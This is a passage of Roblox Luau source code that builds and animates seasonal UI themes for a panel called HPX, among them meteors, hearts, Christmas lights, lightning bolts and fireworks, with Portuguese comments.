						NumberSequenceKeypoint.new(0, 1),
						NumberSequenceKeypoint.new(0.52, 0.52),
						NumberSequenceKeypoint.new(1, 0.02),
					}),
				}, object)
				return object
			end
			local halo = make("Frame", {
				Name = "MeteorHalo", BackgroundColor3 = tint, BackgroundTransparency = 1,
				AnchorPoint = Vector2.new(0.5, 0.5), Size = UDim2.fromOffset(24, 24), ZIndex = 3, Visible = false,
			}, nightScene)
			round(halo, 999)
			local trailGlow = bar("MeteorTrailGlow", tint, 7, 3)
			local trail = bar("MeteorTrail", tint:Lerp(white, 0.38), 3, 4)
			local core = bar("MeteorTrailCore", white, 1.2, 5)
			local head, headParts = cartoonStar("sparkle", nightScene, white, {
				Name = "MeteorStarHead", AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.fromOffset(0, 0), Size = UDim2.fromOffset(17, 17), ZIndex = 7, Visible = false,
			})
			return {
				halo = halo, trailGlow = trailGlow, trail = trail, core = core,
				head = head, headParts = headParts, tint = tint,
				active = false, nextAt = 1.5 + (index - 1) * 4.2,
				started = 0, duration = 1.1, x = 0, y = 0, dx = 0, dy = 0,
				length = 72, angle = 0,
			}
		end
		table.insert(nightMeteors, makeMeteor(1, rgb(148, 214, 255)))
		table.insert(nightMeteors, makeMeteor(2, rgb(204, 176, 255)))
		table.insert(nightMeteors, makeMeteor(3, rgb(255, 220, 186)))
	end

	local function animateNight()
		if not nightScene then return end
		local size = mainFrame.AbsoluteSize
		local width, height = size.X, size.Y
		if width <= 0 or height <= 0 then return end
		for _, star in ipairs(nightStars) do
			local breathe = (math.sin(clock * star.rate + star.phase) + 1) * 0.5
			local alpha = star.alpha * (0.95 + breathe * 0.05)
			local x = star.x + math.sin(clock * 0.10 + star.phase) * star.drift
			local y = star.y + math.cos(clock * 0.08 + star.phase) * star.drift
			star.object.Position = UDim2.fromScale(x, y)
			star.object.Visible = true
			if star.parts then
				for _, part in ipairs(star.parts) do
					part.BackgroundTransparency = 1 - alpha
				end
			else
				star.object.BackgroundTransparency = 1 - alpha
			end
		end
		local moonPulse = (math.sin(clock * 0.42) + 1) * 0.5
		if nightMoon then
			nightMoon.Size = UDim2.fromOffset(37 + moonPulse * 0.7, 37 + moonPulse * 0.7)
		end
		if nightMoonGlow then
			nightMoonGlow.Size = UDim2.fromOffset(66 + moonPulse * 3, 66 + moonPulse * 3)
			nightMoonGlow.BackgroundTransparency = 0.90 - moonPulse * 0.025
		end
		for _, cloud in ipairs(nightClouds) do
			local drift = math.sin(clock * 0.045 + cloud.phase) * 0.008
			cloud.object.Position = UDim2.fromScale(cloud.x + drift, cloud.y)
		end
		for _, meteor in ipairs(nightMeteors) do
			if not meteor.active and clock >= meteor.nextAt then
				meteor.active = true
				meteor.started = clock
				meteor.duration = random:NextNumber(0.95, 1.35)
				meteor.x = random:NextNumber(0.12, 0.68)
				meteor.y = random:NextNumber(0.08, 0.62)
				meteor.dx = random:NextNumber(0.16, 0.28)
				meteor.dy = random:NextNumber(0.12, 0.22)
				meteor.length = random:NextNumber(56, 86)
				meteor.angle = math.deg(math.atan2(meteor.dy * height, meteor.dx * width))
			end
			if meteor.active then
				local t = math.clamp((clock - meteor.started) / meteor.duration, 0, 1)
				local fadeIn = smoothstep(t / 0.16)
				local fadeOut = smoothstep((1 - t) / 0.22)
				local alpha = math.min(fadeIn, fadeOut)
				local travel = t * t * (3 - 2 * t)
				local headX = (meteor.x + meteor.dx * travel) * width
				local headY = (meteor.y + meteor.dy * travel) * height
				local direction = Vector2.new(meteor.dx * width, meteor.dy * height)
				local unitX = direction.X / math.max(direction.Magnitude, 1)
				local unitY = direction.Y / math.max(direction.Magnitude, 1)
				local tailX = headX - unitX * meteor.length
				local tailY = headY - unitY * meteor.length
				local midX, midY = (headX + tailX) * 0.5, (headY + tailY) * 0.5
				local lineLength = math.sqrt((headX - tailX)^2 + (headY - tailY)^2)
				local trailAngle = math.deg(math.atan2(headY - tailY, headX - tailX))
				local function placeBar(bar, thickness, opacity)
					bar.Position = UDim2.fromOffset(midX, midY)
					bar.Size = UDim2.fromOffset(lineLength, thickness)
					bar.Rotation = trailAngle
					bar.BackgroundTransparency = 1 - alpha * opacity
					bar.Visible = alpha > 0.005
				end
				placeBar(meteor.trailGlow, 7, 0.28)
				placeBar(meteor.trail, 3, 0.62)
				placeBar(meteor.core, 1.2, 0.88)
				meteor.halo.Position = UDim2.fromOffset(headX, headY)
				meteor.halo.Size = UDim2.fromOffset(18 + alpha * 10, 18 + alpha * 10)
				meteor.halo.BackgroundTransparency = 1 - alpha * 0.18
				meteor.halo.Visible = alpha > 0.005
				meteor.head.Position = UDim2.fromOffset(headX, headY)
				meteor.head.Rotation = trailAngle + 45
				meteor.head.Visible = alpha > 0.005
				for _, part in ipairs(meteor.headParts) do
					part.BackgroundTransparency = 1 - alpha
				end
				if t >= 1 then
					meteor.active = false
					meteor.nextAt = clock + random:NextNumber(6.5, 11)
					meteor.halo.Visible = false
					meteor.trailGlow.Visible = false
					meteor.trail.Visible = false
					meteor.core.Visible = false
					meteor.head.Visible = false
				end
			end
		end
	end

	local function romanceGradient(blend, fromA, fromB)
		-- Cores fixas e transições suaves; durante a troca de tema, mistura cada
		-- faixa a partir do fundo atual para evitar um salto no fim do tween.
		local stops = {
			{0, rgb(30, 7, 39)},
			{0.28, rgb(77, 12, 57)},
			{0.52, rgb(124, 22, 76)},
			{0.76, rgb(83, 13, 68)},
			{1, rgb(35, 8, 43)},
		}
		local keypoints = table.create(#stops)
		for index, stop in ipairs(stops) do
			local color = stop[2]
			if blend ~= nil and fromA and fromB then
				color = fromA:Lerp(fromB, stop[1]):Lerp(color, blend)
			end
			keypoints[index] = ColorSequenceKeypoint.new(stop[1], color)
		end
		return ColorSequence.new(keypoints)
	end

	local function romanceHeart(parent, size, color)
		local group = make("Frame", {
			BackgroundTransparency = 1, AnchorPoint = Vector2.new(0.5, 0.5),
			Size = UDim2.fromOffset(size * 1.22, size), ZIndex = 56,
		}, parent)
		local heart = assetImage("heart", group, {
			Name = "LoveHeart", Position = UDim2.fromScale(0, 0), Size = UDim2.fromScale(1, 1),
			ImageColor3 = white, ImageTransparency = 1, ZIndex = 57,
		})
		make("UIGradient", {
			Rotation = 90,
			Color = ColorSequence.new(rgb(255, 235, 246), color:Lerp(rgb(194, 35, 102), 0.2)),
		}, heart)
		return {group = group, heart = heart, size = size}
	end

	local function addRomanceDetails()
		local palette = {rgb(255, 42, 113), rgb(255, 90, 190), rgb(255, 130, 165), rgb(255, 196, 220)}
		for i = 1, 16 do
			local heart = romanceHeart(effects, random:NextNumber(15, 31), palette[(i - 1) % #palette + 1])
			heart.phase = random:NextNumber()
			heart.x = random:NextNumber(0.08, 0.92)
			heart.y = random:NextNumber(0.12, 0.88)
			heart.duration = random:NextNumber(2.4, 4.8)
			heart.cycle = nil
			table.insert(romance, heart)
		end
	end

	local function animateRomance()
		for _, heart in ipairs(romance) do
			local timeline = clock / heart.duration + heart.phase
			local cycle = math.floor(timeline)
			local progress = timeline % 1
			if heart.cycle ~= cycle then
				heart.cycle = cycle
				heart.x = random:NextNumber(0.08, 0.92)
				heart.y = random:NextNumber(0.12, 0.88)
			end

			local appear = smoothstep(math.min(progress / 0.22, 1))
			local disappear = smoothstep(math.min((1 - progress) / 0.28, 1))
			local alpha = appear * disappear
			local x = heart.x + math.sin(clock * 1.8 + heart.phase * 9) * 0.012
			local y = heart.y + math.cos(clock * 1.35 + heart.phase * 7) * 0.012
			local growth = 0.18 + 0.82 * smoothstep(math.min(progress / 0.34, 1))
			local size = heart.size * growth * (1 + 0.055 * math.sin(clock * 2.1 + heart.phase * 7))

			heart.group.Position = UDim2.fromScale(x, y)
			heart.group.Size = UDim2.fromOffset(size * 1.22, size)
			heart.group.Rotation = math.sin(clock * 0.72 + heart.phase * 5) * 7
			heart.heart.ImageTransparency = 1 - alpha
		end
	end

	local function addIceDetails()
		local crystals = {
			{0.04, 0.12, 88}, {0.94, 0.15, 66}, {0.08, 0.85, 72},
			{0.91, 0.82, 96}, {0.50, 0.06, 48}, {0.52, 0.94, 58},
		}
		for index, crystal in ipairs(crystals) do
			local item = addDecoration("snowflake", crystal[1], crystal[2], crystal[3],
				index % 2 == 0 and rgb(137, 222, 255) or rgb(222, 250, 255), 0.22, index, 0.003)
			item.spin = index % 2 == 0 and 2 or -2
		end
	end

	local function addChristmasLights()
		local shades = {
			rgb(255, 91, 92), rgb(113, 226, 157), rgb(255, 207, 112),
			rgb(126, 196, 255),
		}
		local points = {}
		local count = 16
		for index = 0, count do
			local x = 0.035 + index / count * 0.93
			local y = 0.026 + math.sin(index / count * math.pi) * 0.038
			table.insert(points, {x, y})
			if index > 0 then addLine(points[index], points[index + 1], rgb(17, 43, 35), 0.86, 1.4, true) end
			if index > 0 and index < count then
				local color = shades[(index - 1) % #shades + 1]
				local group = make("Frame", {
					Name = "ChristmasBulb", BackgroundTransparency = 1, Size = UDim2.fromOffset(14, 19),
					AnchorPoint = Vector2.new(0.5, 0), Position = UDim2.fromScale(x, y), ZIndex = 54,
				}, effects)
				make("Frame", {
					Name = "Socket", BackgroundColor3 = rgb(25, 42, 38), AnchorPoint = Vector2.new(0.5, 0),
					Position = UDim2.new(0.5, 0, 0, 0), Size = UDim2.fromOffset(6, 4), ZIndex = 55,
				}, group)
				local glow = assetImage("halo", group, {
					Name = "Glow", ImageColor3 = color, ImageTransparency = 1,
					AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, 0, 0, 10),
					Size = UDim2.fromOffset(21, 21), ZIndex = 53,
				})
				local lamp = assetImage("dot", group, {
					Name = "Lamp", ImageColor3 = color, ImageTransparency = 1,
					AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, 0, 0, 10),
					Size = UDim2.fromOffset(8, 10), ZIndex = 55,
				})
				local highlight = assetImage("dot", group, {
					Name = "Highlight", ImageColor3 = white, ImageTransparency = 1,
					AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, -1, 0, 8),
					Size = UDim2.fromOffset(2, 3), ZIndex = 56,
				})
				table.insert(bulbs, {object = group, glow = glow, lamp = lamp, highlight = highlight, phase = index * 0.73})
			end
		end
		for index, point in ipairs({{0.13, 0.17}, {0.87, 0.18}, {0.16, 0.82}, {0.84, 0.80}}) do
			addDecoration("sparkle", point[1], point[2], 9 + index % 2 * 2, rgb(255, 221, 164), 0.22, index, 0.003)
		end
	end

	local function roundedBorderPoint(distance, width, height, radius)
		local straightWidth = math.max(width - radius * 2, 0)
		local straightHeight = math.max(height - radius * 2, 0)
		local arcLength = math.pi * radius * 0.5
		if distance < straightWidth then
			return radius + distance, 2, 0
		end
		distance -= straightWidth
		if distance < arcLength then
			local angle = -math.pi * 0.5 + distance / radius
			return width - radius + math.cos(angle) * (radius - 2),
				radius + math.sin(angle) * (radius - 2), math.deg(angle) + 90
		end
		distance -= arcLength
		if distance < straightHeight then
			return width - 2, radius + distance, 90
		end
		distance -= straightHeight
		if distance < arcLength then
			local angle = distance / radius
			return width - radius + math.cos(angle) * (radius - 2),
				height - radius + math.sin(angle) * (radius - 2), math.deg(angle) + 90
		end
		distance -= arcLength
		if distance < straightWidth then
			return width - radius - distance, height - 2, 0
		end
		distance -= straightWidth
		if distance < arcLength then
			local angle = math.pi * 0.5 + distance / radius
			return radius + math.cos(angle) * (radius - 2),
				height - radius + math.sin(angle) * (radius - 2), math.deg(angle) + 90
		end
		distance -= arcLength
		if distance < straightHeight then
			return 2, height - radius - distance, 90
		end
		distance -= straightHeight
		local angle = math.pi + distance / radius
		return radius + math.cos(angle) * (radius - 2),
			radius + math.sin(angle) * (radius - 2), math.deg(angle) + 90
	end

	local function layoutCandyCane()
		-- Continuous rounded stroke; no detached stripe segments.
	end

	local function addCandyCane()
		-- The candy stripe gradient is applied directly to the panel stroke.
	end

	local electric = {}
	local function buildElectric()
		table.clear(electric)
		for bolt = 1, 3 do
			local path = {}
			for segment = 1, 10 do
				local layers = {}
				for j, thickness in ipairs({14, 7, 2.5}) do
					layers[j] = make("Frame", {
						AnchorPoint = Vector2.new(.5, .5),
						BackgroundColor3 = j == 1 and rgb(72, 42, 255) or j == 2 and rgb(29, 188, 255) or rgb(232, 253, 255),
						BackgroundTransparency = 1, ZIndex = 50 + j,
					}, effects)
					round(layers[j], 5)
				end
				path[segment] = layers
			end
			electric[bolt] = path
		end
	end
	local electricTick = -1
	local electricFlash = {nextAt = 0, started = 0, duration = 0, active = false}
	local function animateElectric()
		local w,h = effects.AbsoluteSize.X,effects.AbsoluteSize.Y
		local scale = uiScale(mainFrame)
		if electricFlash.nextAt == 0 then
			electricFlash.nextAt = clock + random:NextNumber(1.1, 2.8)
		end
		if not electricFlash.active and clock >= electricFlash.nextAt then
			electricFlash.active = true
			electricFlash.started = clock
			electricFlash.duration = random:NextNumber(.22, .46)
			electricFlash.nextAt = clock + electricFlash.duration + random:NextNumber(1.8, 4.2)
			electricTick = -1
		end
		local energy = 0
		if electricFlash.active then
			local phase = (clock - electricFlash.started) / electricFlash.duration
			if phase >= 1 then
				electricFlash.active = false
			else
				local flicker = .72 + math.max(0, math.sin(clock * 46)) * .28
				energy = math.sin(math.pi * phase) ^ 1.15 * flicker
			end
		end
		if electricFlash.active and electricTick < 0 then
			electricTick = 1
			local function edgePoint(side, t)
				if side == 1 then return Vector2.new((.12 + t * .76) * w, -.03 * h) end
				if side == 2 then return Vector2.new(1.03 * w, (.10 + t * .70) * h) end
				if side == 3 then return Vector2.new((.12 + t * .76) * w, 1.03 * h) end
				return Vector2.new(-.03 * w, (.10 + t * .70) * h)
			end
			for bolt, path in ipairs(electric) do
				local active = bolt == 1 or random:NextNumber() > .48
				local points = {}
				local side = random:NextInteger(1, 4)
				local start = edgePoint(side, random:NextNumber(.08, .92))
				local target = Vector2.new(random:NextNumber(.22, .78) * w, random:NextNumber(.20, .76) * h)
				local delta = target - start
				local length = math.max(delta.Magnitude, 1)
				local normal = Vector2.new(-delta.Y / length, delta.X / length)
				for index = 1, 11 do
					local t = (index - 1) / 10
					local point = start:Lerp(target, t)
					if index > 1 and index < 11 then
						point += normal * random:NextNumber(-.13, .13) * math.min(w, h)
					end
					points[index] = point
				end
				for segment, layers in ipairs(path) do
					local a, b = points[segment], points[segment + 1]
					local d = b - a
					for j, object in ipairs(layers) do
						object:SetAttribute("HPXLightningActive", active)
						object.Position = UDim2.fromOffset((a.X + b.X) * .5 / scale, (a.Y + b.Y) * .5 / scale)
						object.Size = UDim2.fromOffset(d.Magnitude / scale + 2, ({14, 7, 2.5})[j])
						object.Rotation = math.deg(math.atan2(d.Y, d.X))
					end
				end
			end
		end
		for _, path in ipairs(electric) do
			for _, layers in ipairs(path) do
				local active = layers[1]:GetAttribute("HPXLightningActive") == true
				for j, object in ipairs(layers) do
					object.BackgroundTransparency = active and 1 - energy * ({.20, .58, 1})[j] or 1
				end
			end
		end
		return energy
	end
	local function buildEffects(entry)
		clearEffects()
		if not entry.effect or not motion then return end
		effects = make("Frame", {
			Name = "HPXThemeEffects", BackgroundTransparency = 1, ClipsDescendants = true,
			Position = UDim2.fromScale(0, 0), Size = UDim2.fromScale(1, 1), ZIndex = 0,
		}, mainFrame)
		effects:SetAttribute("HPXThemeOwned", true)
		if entry.effect == "lightning" then
			electricTick = -1
			electricFlash.nextAt = 0
			electricFlash.started = 0
			electricFlash.duration = 0
			electricFlash.active = false
			buildElectric()
		end
		local christmas = entry.id == "natal"
		rim = make("UIStroke", {
			Name = "HPXThemeRim", Color = (christmas or entry.id == "namorados") and white or entry.ink,
			Thickness = christmas and 2.6 or entry.id == "halloween" and 2.4 or entry.id == "raios" and 3.5 or entry.id == "ano-novo" and 3 or entry.id == "namorados" and 3 or entry.id == "galaxia" and 1.8 or 2.2,
			Transparency = christmas and 0.12 or entry.id == "halloween" and 0.14 or entry.id == "raios" and 0.08 or entry.id == "ano-novo" and 0.12 or entry.id == "galaxia" and 0.10 or 0.28,
			ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
		}, mainFrame)
		local rimColor
		if christmas then
			local keys = {}
			for i = 0, 8 do
				local t = i / 8
				keys[#keys+1] = ColorSequenceKeypoint.new(t, i % 2 == 0 and rgb(255,245,235) or rgb(235,28,52))
			end
			rimColor = ColorSequence.new(keys)
		elseif entry.id == "raios" then
			rimColor = ColorSequence.new({
				ColorSequenceKeypoint.new(0, rgb(74, 47, 255)), ColorSequenceKeypoint.new(.22, rgb(31, 150, 255)),
				ColorSequenceKeypoint.new(.48, rgb(207, 250, 255)), ColorSequenceKeypoint.new(.72, rgb(40, 231, 255)),
				ColorSequenceKeypoint.new(1, rgb(143, 63, 255)),
			})
		elseif entry.id == "halloween" then
			rimColor = ColorSequence.new({
				ColorSequenceKeypoint.new(0, rgb(130, 83, 221)),
				ColorSequenceKeypoint.new(0.34, rgb(196, 165, 255)),
				ColorSequenceKeypoint.new(0.62, rgb(112, 232, 183)),
				ColorSequenceKeypoint.new(1, rgb(255, 163, 109)),
			})
		elseif entry.id == "ano-novo" then
			rimColor = ColorSequence.new({
				ColorSequenceKeypoint.new(0, rgb(255, 155, 44)), ColorSequenceKeypoint.new(.22, rgb(255, 224, 126)),
				ColorSequenceKeypoint.new(.48, rgb(255, 251, 220)), ColorSequenceKeypoint.new(.74, rgb(255, 190, 52)),
				ColorSequenceKeypoint.new(1, rgb(255, 120, 28)),
			})
		elseif entry.id == "galaxia" then
			rimColor = ColorSequence.new({
				ColorSequenceKeypoint.new(0, rgb(101, 191, 255)), ColorSequenceKeypoint.new(0.22, rgb(120, 72, 199)),
				ColorSequenceKeypoint.new(0.46, rgb(181, 138, 255)), ColorSequenceKeypoint.new(0.68, rgb(101, 191, 255)),
				ColorSequenceKeypoint.new(1, rgb(71, 37, 140)),
			})
		elseif entry.id == "namorados" then
			rimColor = ColorSequence.new({
				ColorSequenceKeypoint.new(0, rgb(255, 74, 133)), ColorSequenceKeypoint.new(0.33, rgb(255, 173, 187)),
				ColorSequenceKeypoint.new(0.66, rgb(255, 77, 91)), ColorSequenceKeypoint.new(1, rgb(255, 74, 133)),
			})
		elseif entry.id == "gelo" then
			rimColor = ColorSequence.new({
				ColorSequenceKeypoint.new(0, rgb(114, 216, 255)), ColorSequenceKeypoint.new(0.5, rgb(235, 253, 255)),
				ColorSequenceKeypoint.new(1, rgb(114, 216, 255)),
			})
		else
			rimColor = ColorSequence.new(entry.ink, entry.ink:Lerp(white, 0.65))
		end
		rimGradient = make("UIGradient", {Color = rimColor, Rotation = 25}, rim)
		if entry.id == "galaxia" then
			galaxyBorderGlow = make("UIStroke", {
				Name = "HPXGalaxyBorderGlow", Color = rgb(101, 191, 255), Thickness = 5,
				Transparency = 0.84, ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
			}, mainFrame)
			galaxyBorderGradient = make("UIGradient", {
				Color = ColorSequence.new({
					ColorSequenceKeypoint.new(0, rgb(37, 38, 107)),
					ColorSequenceKeypoint.new(0.38, rgb(101, 191, 255)),
					ColorSequenceKeypoint.new(0.52, rgb(181, 138, 255)),
					ColorSequenceKeypoint.new(0.72, rgb(120, 72, 199)),
					ColorSequenceKeypoint.new(1, rgb(37, 38, 107)),
				}), Rotation = 18,
			}, galaxyBorderGlow)
		end
		local kind = entry.effect
		local fireworkPalette = {
			rgb(255, 214, 91), rgb(255, 147, 47), rgb(255, 92, 132),
			rgb(104, 221, 255), rgb(187, 126, 255),
		}
		for i = 1, (kind == "hearts" and 0 or entry.amount) do
			-- Raios usam somente pontos nativos; o asset sparkle vira estrela quando falha.
			local key = kind == "lightning" and "dot"
				or kind == "hearts" and "heart"
				or kind == "ghosts" and (i % 3 == 0 and "sparkle" or "ghost")
				or kind == "fireworks" and (i % 4 == 0 and "sparkle" or "dot")
				or kind == "night" and "dot"
				or kind == "ice" and (i % 4 == 0 and "dot" or "snowflake")
				or kind == "snow" and (i % 3 == 0 and "snowflake" or "dot")
				or kind == "stars" and (i % 9 == 0 and "star" or i % 3 == 0 and "sparkle" or "dot")
				or "sparkle"
			local depth = random:NextNumber(0, 1)
			local size = kind == "hearts" and (key == "heart" and 12 + depth * 18 or 5 + depth * 7)
				or kind == "ghosts" and (key == "ghost" and 24 + depth * 10 or 5 + depth * 5)
				or kind == "fireworks" and (key == "sparkle" and 8 + depth * 6 or 3 + depth * 4)
				or key == "dot" and (kind == "stars" and 1.5 + depth * 2.5 or 2 + depth * 3)
				or kind == "stars" and (key == "star" and 9 + depth * 9 or 5 + depth * 9)
				or kind == "snow" and (key == "snowflake" and 9 + depth * 6 or 2 + depth * 2)
				or kind == "ice" and (key == "snowflake" and 9 + depth * 8 or 2 + depth * 2.5)
				or (10 + depth * 12)
			local palette
			if kind == "hearts" then
				palette = {rgb(255, 83, 142), rgb(255, 130, 170), rgb(255, 190, 200), rgb(255, 74, 105), rgb(255, 218, 222)}
			elseif kind == "stars" then
				palette = {rgb(164, 192, 255), rgb(209, 173, 255), rgb(124, 226, 255), rgb(255, 190, 235), rgb(255, 255, 255)}
			elseif kind == "ice" then
				palette = {rgb(214, 249, 255), rgb(139, 225, 255), rgb(118, 189, 255)}
			elseif kind == "lightning" then
				palette = {rgb(93, 218, 255), rgb(175, 104, 255), rgb(226, 250, 255), rgb(38, 151, 255)}
			elseif kind == "night" then
				palette = {rgb(188, 232, 255), rgb(105, 184, 255), rgb(226, 248, 255)}
			elseif kind == "ghosts" then
				palette = {rgb(244, 232, 255), rgb(220, 255, 239), rgb(218, 231, 255), rgb(255, 226, 245)}
			end
			local fireworkGroup = math.floor((i - 1) / 12)
			local color = kind == "fireworks" and fireworkPalette[fireworkGroup % #fireworkPalette + 1]:Lerp(white, depth * 0.32)
				or palette and palette[(i - 1) % #palette + 1]
				or kind == "snow" and (i % 7 == 0 and rgb(255, 225, 155) or white)
				or entry.ink:Lerp(white, depth * 0.5)
			local object, customParts, ghostFaceParts
			if (kind == "snow" or kind == "ice") and key == "snowflake" then
				object, customParts = cartoonSnowflake(effects, color, {
					Name = kind == "ice" and "IceCrystal" or "ChristmasFlake",
					AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
					Size = UDim2.fromOffset(size, size), ZIndex = 50,
				}, kind == "ice")
			elseif kind == "ghosts" and key == "ghost" then
				object, customParts, ghostFaceParts = cartoonGhost(effects, color, {
					Name = "HalloweenGhost", AnchorPoint = Vector2.new(0.5, 0.5),
					Position = UDim2.fromScale(0.5, 0.5), Size = UDim2.fromOffset(size, size), ZIndex = 50,
				})
			elseif kind == "ghosts" and key == "sparkle" then
				object, customParts = cartoonStar("sparkle", effects, color, {
					Name = "GhostWisp", AnchorPoint = Vector2.new(0.5, 0.5),
					Position = UDim2.fromScale(0.5, 0.5), Size = UDim2.fromOffset(size, size), ZIndex = 50,
				})
			else
				object = assetImage(key, effects, {
					Name = "Particle", ImageColor3 = color, ImageTransparency = 1,
					Size = UDim2.fromOffset(size, size), AnchorPoint = Vector2.new(0.5, 0.5), ZIndex = 50,
				})
			end
			local glow
			if (kind == "hearts" and key == "heart") or (kind == "stars" and key ~= "dot") then
				glow = assetImage("halo", object, {
					Name = "Glow", ImageColor3 = color, ImageTransparency = 1,
					AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.fromScale(0.5, 0.5),
					Size = UDim2.fromScale(2.5, 2.5), ZIndex = 49,
				})
			end
			local trail
			if kind == "fireworks" then
				trail = make("Frame", {
					Name = "FireworkTrail", BackgroundColor3 = color, BackgroundTransparency = 1,
					AnchorPoint = Vector2.new(0.5, 0.5), Size = UDim2.fromOffset(4, 2), ZIndex = 49,
				}, effects)
				round(trail, 2)
				make("UIGradient", {Transparency = NumberSequence.new({
					NumberSequenceKeypoint.new(0, 1), NumberSequenceKeypoint.new(.45, .38),
					NumberSequenceKeypoint.new(1, 0),
				})}, trail)
			end
			local x, y = openPoint(size * 0.5)
			local duration = kind == "hearts" and 12 - depth * 4
				or kind == "snow" and 13 - depth * 6
				or kind == "ice" and 16 - depth * 7
				or 16 - depth * 7
			table.insert(particles, {
				object = object, glow = glow, key = key, size = size, x = x, y = y,
				customParts = customParts, ghostFaceParts = ghostFaceParts,
				opacity = kind == "stars" and 0.5 + depth * 0.45 or 0.4 + depth * 0.5,
				phase = random:NextNumber(0, 1), duration = duration,
				sway = random:NextNumber(kind == "hearts" and 0.012 or 0.006, kind == "hearts" and 0.035 or 0.025),
				drift = random:NextNumber(-0.035, 0.035), spin = random:NextNumber(-20, 20),
				trail = trail,
				angle = kind == "fireworks"
					and ((i - 1) % 12) / 12 * math.pi * 2 + random:NextNumber(-0.06, 0.06)
					or (i % 8) / 8 * math.pi * 2,
				group = kind == "fireworks" and fireworkGroup or math.floor((i - 1) / 8),
			})
		end
		if entry.id == "raios" then
			addNightDetails()
		elseif entry.id == "natal" then
			addChristmasLights()
		elseif entry.id == "galaxia" then
			addGalaxyDetails()
		elseif entry.id == "namorados" then
			addRomanceDetails()
		end
		sendLayerBehindPanel(effects)
		sendLayerBehindPanel(nightScene)
		sendLayerBehindPanel(galaxyScene)
	end

	local function restore()
		gradient.Enabled = false
		mainFrame.BackgroundColor3 = originalColor
		root.BackgroundTransparency = originalRootTransparency
		for object, enabled in pairs(originalGradients) do
			if object.Parent then object.Enabled = enabled end
		end
		if hpxLabel and originalLogo then
			hpxLabel.TextColor3 = originalLogo.TextColor3
			hpxLabel.TextStrokeColor3 = originalLogo.TextStrokeColor3
			hpxLabel.TextStrokeTransparency = originalLogo.TextStrokeTransparency
			if logoGradient then logoGradient.Enabled = false end
			if logoStroke then logoStroke.Enabled = false end
		end
	end

	local function setLogoTheme(entry)
		if not hpxLabel or not originalLogo or not logoGradient or not logoStroke then return end
		if entry.id == "original" then
			restore()
			return
		end
		root.BackgroundTransparency = entry.id == "raios" and 0.08 or originalRootTransparency
		local ink = entry.ink or entry.a
		local colors
		if entry.id == "raios" then
			colors = ColorSequence.new({
				ColorSequenceKeypoint.new(0, rgb(126, 72, 255)),
				ColorSequenceKeypoint.new(.32, rgb(50, 209, 255)),
				ColorSequenceKeypoint.new(.55, rgb(238, 253, 255)),
				ColorSequenceKeypoint.new(.82, rgb(78, 122, 255)),
				ColorSequenceKeypoint.new(1, rgb(184, 64, 255)),
			})
		elseif entry.id == "ano-novo" then
			colors = ColorSequence.new({
				ColorSequenceKeypoint.new(0, rgb(255, 150, 36)),
				ColorSequenceKeypoint.new(.35, rgb(255, 235, 133)),
				ColorSequenceKeypoint.new(.55, white),
				ColorSequenceKeypoint.new(.78, rgb(255, 191, 55)),
				ColorSequenceKeypoint.new(1, rgb(255, 117, 25)),
			})
		elseif entry.id == "natal" then
			colors = ColorSequence.new(rgb(255, 247, 228), rgb(238, 50, 72))
		elseif entry.id == "namorados" then
			colors = ColorSequence.new(rgb(255, 231, 244), rgb(255, 66, 143))
		elseif entry.id == "galaxia" then
			colors = ColorSequence.new({
				ColorSequenceKeypoint.new(0, rgb(101, 191, 255)),
				ColorSequenceKeypoint.new(0.38, rgb(181, 138, 255)),
				ColorSequenceKeypoint.new(0.68, white),
				ColorSequenceKeypoint.new(1, rgb(120, 72, 199)),
			})
		else
			colors = ColorSequence.new(ink, ink:Lerp(white, 0.65))
		end
		hpxLabel.TextColor3 = white
		hpxLabel.TextStrokeColor3 = ink
		hpxLabel.TextStrokeTransparency = 0.82
		logoGradient.Color = colors
		logoGradient.Enabled = true
		logoStroke.Color = ink
		logoStroke.Thickness = entry.effect == "night" and 1.4 or entry.id == "ano-novo" and 1.6 or entry.id == "galaxia" and 1.35 or 1.2
		logoStroke.Transparency = motion and 0.22 or 0.38
		logoStroke.Enabled = true
	end

	local function animate(dt)
		accumulator += dt
		if accumulator < 1 / 30 then return end
		local step = math.min(accumulator, 0.1)
		accumulator = 0
		clock += step
		if transition then
			transition.elapsed += step
			local t = math.min(transition.elapsed / 0.35, 1)
			t = 1 - (1 - t) ^ 3
			liveA = transition.a:Lerp(transition.target.a, t)
			liveB = transition.b:Lerp(transition.target.b, t)
			if current == "namorados" then
				gradient.Color = romanceGradient(t, transition.a, transition.b)
			else
				gradient.Color = ColorSequence.new(liveA, liveB)
			end
			if t >= 1 then
				transition = nil
				if current == "original" then
					restore()
				elseif not catalog[current].effect then
					gradient.Enabled = false
					mainFrame.BackgroundColor3 = liveA
				end
				updateRenderer()
			end
		end
		local entry = catalog[current]
		if motion and logoGradient and logoGradient.Enabled then
			logoGradient.Rotation = (25 + clock * (entry.effect == "night" and 22 or entry.id == "ano-novo" and 34 or 18)) % 360
			logoGradient.Offset = Vector2.new(math.sin(clock * 0.55) * 0.18, math.cos(clock * 0.38) * 0.06)
			if logoStroke then
				local glow = (math.sin(clock * 2.1) + 1) * 0.5
				logoStroke.Transparency = math.clamp(0.34 - glow * 0.16, 0.1, 0.36)
			end
		end
		if not motion or not entry.effect or not effects then return end
		if entry.effect == "night" then animateNight() end
		if entry.id == "galaxia" then animateGalaxy() end
		local electricEnergy
		if entry.effect == "lightning" then electricEnergy = animateElectric() end
		if entry.id == "namorados" then animateRomance() end
		if entry.id == "galaxia" then
			gradient.Rotation = 0
			gradient.Offset = Vector2.zero
		elseif entry.id == "namorados" then
			gradient.Rotation = 0
			gradient.Offset = Vector2.zero
		elseif entry.effect == "night" then
			gradient.Rotation = 90 + math.sin(clock * 0.045) * 2
			gradient.Offset = Vector2.new(math.sin(clock * 0.04) * 0.035, math.cos(clock * 0.035) * 0.025)
		elseif entry.id == "halloween" then
			gradient.Rotation = 118 + math.sin(clock * 0.06) * 3
			gradient.Offset = Vector2.new(math.sin(clock * 0.035) * 0.045, math.cos(clock * 0.04) * 0.03)
		else
			gradient.Rotation = 28 + math.sin(clock * 0.3) * 18
